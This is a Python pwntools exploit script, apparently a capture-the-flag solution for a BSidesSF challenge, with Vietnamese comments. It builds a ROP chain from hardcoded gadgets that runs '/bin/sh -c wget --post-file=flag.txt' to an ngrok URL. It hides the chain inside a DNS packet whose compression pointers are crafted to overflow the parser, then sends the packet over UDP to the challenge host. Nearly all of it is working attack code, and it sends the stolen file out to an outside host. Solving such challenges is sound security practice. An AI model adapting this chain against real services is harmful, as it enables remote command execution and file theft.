from pwn import *

# =================================================================
# 1. SETUP THÔNG TIN NGƯỜI NHẬN (CẬP NHẬT THEO NGROK HTTP CỦA BẠN)
# =================================================================
# Thay bằng URL ngrok của bạn (Nhớ bỏ dấu / ở cuối)
MY_URL = "http://84e8-115-73-189-87.ngrok-free.app"

# Lệnh dùng wget để POST file cờ qua cổng Web (Vượt 100% Firewall)
cmd_str = f"wget --post-file=flag.txt {MY_URL}".encode()

# =================================================================
# 2. CÁC ĐỊA CHỈ GADGET
# =================================================================
POP_RDI = 0x4028f0
POP_RSI = 0x40fd82
POP_RDX_RBX = 0x46abb7 
POP_RAX = 0x43a257
RET = 0x4028f1           
SYSCALL = 0x4011a2
MOV_RDI_RDX = 0x4322d3
ADD_RSP_8 = 0x401012     
BSS_ADDR = 0x4a8280 + 0x500

# =================================================================
# 3. HÀM GHI BỘ NHỚ
# =================================================================
def write_mem(addr, data):
    chain = b''
    if len(data) % 8 != 0:
        data += b'\x00' * (8 - (len(data) % 8))
        
    for i in range(0, len(data), 8):
        block = data[i:i+8]
        chain += p64(POP_RDI) + p64(addr + i)
        chain += p64(POP_RDX_RBX) + block + p64(0)
        chain += p64(MOV_RDI_RDX)
    return chain

# =================================================================
# 4. ÉP XUNG ROP CHAIN & MẢNG ARGV
# =================================================================
all_strings = b"/bin/sh\x00-c\x00" + cmd_str + b"\x00"

STR_SH = BSS_ADDR
STR_C = BSS_ADDR + 8
STR_CMD = BSS_ADDR + 11

ARGV_ARRAY = BSS_ADDR + len(all_strings)
if ARGV_ARRAY % 8 != 0:
    ARGV_ARRAY += 8 - (ARGV_ARRAY % 8)

rop = b''
rop += write_mem(BSS_ADDR, all_strings)
rop += write_mem(ARGV_ARRAY, p64(STR_SH) + p64(STR_C) + p64(STR_CMD) + p64(0))

rop += p64(POP_RDI) + p64(STR_SH)
rop += p64(POP_RSI) + p64(ARGV_ARRAY)
rop += p64(POP_RDX_RBX) + p64(0) + p64(0)
rop += p64(POP_RAX) + p64(59)
rop += p64(SYSCALL)

while len(rop) % 112 != 0:
    rop += p64(RET)

labels = b''
for i in range(0, len(rop), 112):
    chunk = rop[i:i+112]
    chunk += p64(ADD_RSP_8) 
    chunk += b'A' * 7       
    labels += bytes([127]) + chunk

# =================================================================
# 5. SUPER AMPLIFICATION (1072 BYTES PADDING)
# =================================================================
packet = b'\x13\x37\x01\x00\x00\x01' + b'\x00\x00' * 3

base_offset = 12 
overlap_block = bytearray(b'C' * 130)

lengths = [127, 124, 121, 118, 115, 112, 109, 106, 103, 27]
for i, l in enumerate(lengths):
    overlap_block[i] = l

def set_ptr(offset_in_block, target_absolute_offset):
    overlap_block[offset_in_block] = 0xc0 | (target_absolute_offset >> 8)
    overlap_block[offset_in_block + 1] = target_absolute_offset & 0xff

pointers_locs = [128, 126, 124, 122, 120, 118, 116, 114, 112, 37]
for k, ptr_loc in enumerate(pointers_locs):
    if k < len(pointers_locs) - 1:
        set_ptr(ptr_loc, base_offset + k + 1)
    else:
        rop_offset = base_offset + 130
        set_ptr(ptr_loc, rop_offset)

packet += overlap_block
packet += labels 
packet += b'\x00' 

# if len(packet) > 1024:
#     log.error(f"Kích thước {len(packet)} bytes - QUÁ GIỚI HẠN! URL ngrok quá dài.")
# else:
#     log.success(f"Tổng kích thước: {len(packet)} bytes (Sẵn sàng vượt rào!)")

io = remote('nameme-5c8bc3ce.challenges.bsidessf.net', 53535, typ='udp')
io.send(packet)